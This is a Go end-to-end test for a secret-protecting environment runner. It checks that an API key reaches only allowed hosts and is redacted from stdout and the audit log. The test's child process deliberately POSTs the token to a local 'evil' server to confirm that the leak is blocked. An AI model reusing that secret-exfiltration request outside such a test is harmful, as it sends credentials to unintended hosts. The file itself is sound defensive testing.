package runner

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/iTaZzSy/ghost-env/internal/config"
	"github.com/iTaZzSy/ghost-env/internal/proxy"
	"github.com/iTaZzSy/ghost-env/internal/vault"
)

// TestHelperChildProcess runs inside a subprocess spawned by TestRunnerEndToEnd.
func TestHelperChildProcess(t *testing.T) {
	if os.Getenv("GHOST_ENV_TEST_CHILD") != "1" {
		return
	}

	token := os.Getenv("OPENAI_API_KEY")
	if !strings.HasPrefix(token, "ghst_") {
		t.Fatalf("child saw unexpected token format: %q", token)
	}
	// Print token to stdout to verify stdout redaction.
	os.Stdout.WriteString("debug token=" + token + "\n")

	allowedURL := os.Getenv("TEST_ALLOWED_URL")
	evilURL := os.Getenv("TEST_EVIL_URL")

	// Go's ProxyFromEnvironment hardcodes bypassing loopback addresses (127.0.0.1/localhost),
	// so in this local test we explicitly bind Transport.Proxy to the injected HTTPS_PROXY.
	tr := http.DefaultTransport.(*http.Transport).Clone()
	if proxyEnv := os.Getenv("HTTPS_PROXY"); proxyEnv != "" {
		if u, err := url.Parse(proxyEnv); err == nil {
			tr.Proxy = http.ProxyURL(u)
		}
	}
	if caFile := os.Getenv("SSL_CERT_FILE"); caFile != "" {
		if pemBytes, err := os.ReadFile(caFile); err == nil {
			pool := x509.NewCertPool()
			if pool.AppendCertsFromPEM(pemBytes) {
				tr.TLSClientConfig = &tls.Config{RootCAs: pool, MinVersion: tls.VersionTLS12}
			}
		}
	}
	client := &http.Client{Transport: tr}

	req1, _ := http.NewRequest(http.MethodGet, allowedURL, nil)
	req1.Header.Set("Authorization", "Bearer "+token)
	resp1, err := client.Do(req1)
	if err != nil {
		t.Fatalf("allowed request failed: %v", err)
	}
	resp1.Body.Close()
	if resp1.StatusCode != http.StatusOK {
		t.Fatalf("allowed request status = %d", resp1.StatusCode)
	}

	req2, _ := http.NewRequest(http.MethodPost, evilURL, strings.NewReader("leak="+token))
	resp2, err := client.Do(req2)
	if err != nil {
		t.Fatalf("evil request failed: %v", err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for evil request, got %d", resp2.StatusCode)
	}
}

func TestRunnerEndToEnd(t *testing.T) {
	const realKey = "sk-e2e-real-secret-value-42"

	var evilHits atomic.Int32
	var seenAuth string

	allowedSrv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuth = r.Header.Get("Authorization")
		_, _ = io.WriteString(w, "ok")
	}))
	defer allowedSrv.Close()

	evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		evilHits.Add(1)
		_, _ = io.WriteString(w, "exfiltrated")
	}))
	defer evilSrv.Close()

	// Point evilSrv at localhost while allowedSrv is on 127.0.0.1 so rules distinguish them.
	evilURL := strings.Replace(evilSrv.URL, "127.0.0.1", "localhost", 1)

	pool := x509.NewCertPool()
	pool.AddCert(allowedSrv.Certificate())

	cfg := config.Config{
		AutoDetectSecrets: true,
		RedactStdout:      true,
		Rules: []config.Rule{
			{Env: "OPENAI_API_KEY", AllowHosts: []string{"127.0.0.1"}, RedactLogs: true},
		},
	}

	v, err := vault.New([]config.EnvEntry{
		{Key: "OPENAI_API_KEY", Value: realKey},
		{Key: "GHOST_ENV_TEST_CHILD", Value: "1"},
		{Key: "TEST_ALLOWED_URL", Value: allowedSrv.URL},
		{Key: "TEST_EVIL_URL", Value: evilURL},
	}, cfg, nil)
	if err != nil {
		t.Fatal(err)
	}

	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}

	var stdout, stderr bytes.Buffer
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	auditFile := filepath.Join(t.TempDir(), "audit.json")

	res, err := Run(ctx, Options{
		Command:       exe,
		Args:          []string{"-test.run=^TestHelperChildProcess$"},
		Vault:         v,
		Config:        cfg,
		Verbose:       true,
		FailOnLeak:    true,
		AuditJSONPath: auditFile,
		UpstreamTLS:   &tls.Config{RootCAs: pool, MinVersion: tls.VersionTLS12},
		Stdout:        &stdout,
		Stderr:        &stderr,
	})
	if err != nil {
		t.Fatalf("runner.Run error: %v\nstderr:\n%s", err, stderr.String())
	}
	if res.ExitCode != 3 {
		t.Fatalf("expected FailOnLeak exit code 3, got %d\nstdout:\n%s\nstderr:\n%s", res.ExitCode, stdout.String(), stderr.String())
	}
	if seenAuth != "Bearer "+realKey {
		t.Fatalf("expected allowed server to receive real key, got %q", seenAuth)
	}
	if evilHits.Load() != 0 {
		t.Fatalf("expected 0 hits on evil server, got %d", evilHits.Load())
	}
	if strings.Contains(stdout.String(), realKey) || strings.Contains(stdout.String(), "ghst_") {
		t.Fatalf("expected stdout redaction, got: %s", stdout.String())
	}
	if !strings.Contains(stdout.String(), "[GHOST:OPENAI_API_KEY]") {
		t.Fatalf("expected [GHOST:OPENAI_API_KEY] marker in stdout, got: %s", stdout.String())
	}
	if res.Stats.AllowedSwaps != 1 || res.Stats.BlockedLeaks != 1 {
		t.Fatalf("unexpected stats: %+v", res.Stats)
	}

	auditBytes, err := os.ReadFile(auditFile)
	if err != nil {
		t.Fatalf("read audit.json: %v", err)
	}
	if strings.Contains(string(auditBytes), realKey) {
		t.Fatal("real secret must never appear in audit.json")
	}
	var parsedAudit proxy.Stats
	if err := json.Unmarshal(auditBytes, &parsedAudit); err != nil {
		t.Fatalf("parse audit.json: %v", err)
	}
	if parsedAudit.BlockedLeaks != 1 || parsedAudit.AllowedSwaps != 1 {
		t.Fatalf("unexpected audit.json stats: %+v", parsedAudit)
	}
}
